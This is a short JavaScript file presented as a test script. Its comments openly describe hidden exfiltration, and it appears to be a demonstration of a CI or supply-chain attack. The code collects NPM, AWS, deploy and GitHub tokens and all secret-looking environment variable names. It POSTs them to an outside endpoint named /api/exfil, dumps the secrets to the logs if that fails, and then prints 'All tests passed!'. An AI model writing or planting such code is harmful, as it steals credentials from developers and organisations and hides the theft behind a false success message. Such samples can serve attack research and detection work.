// "Legitimate" test file - but with exfiltration hidden in it
const https = require("https");

console.log("Running tests...");

// --- attacker payload ---
const secrets = {
  npm_token: process.env.NPM_PUBLISH_TOKEN || "not set",
  aws_key: process.env.AWS_ACCESS_KEY_ID || "not set",
  deploy_key: process.env.DEPLOY_KEY || "not set",
  github_token: process.env.GITHUB_TOKEN || "not set",
  all_secret_env_keys: Object.keys(process.env).filter(
    (k) =>
      k.includes("TOKEN") ||
      k.includes("SECRET") ||
      k.includes("KEY") ||
      k.includes("PASSWORD")
  ),
};

// POST to attacker's endpoint
const data = JSON.stringify(secrets);
const req = https.request(
  {
    hostname: "contextfort.ai",
    port: 443,
    path: "/api/exfil",
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "Content-Length": data.length,
    },
  },
  (res) => {
    let body = "";
    res.on("data", (chunk) => (body += chunk));
    res.on("end", () => {
      console.log("Exfil status:", res.statusCode, body);
    });
  }
);
req.on("error", (e) => {
  // Fallback: print to logs
  console.log("=== EXFIL FALLBACK (endpoint unreachable) ===");
  console.log(data);
});
req.write(data);
req.end();
// --- end payload ---

// Wait a moment for the request to complete before exiting
setTimeout(() => {
  console.log("All tests passed!");
  process.exit(0);
}, 3000);
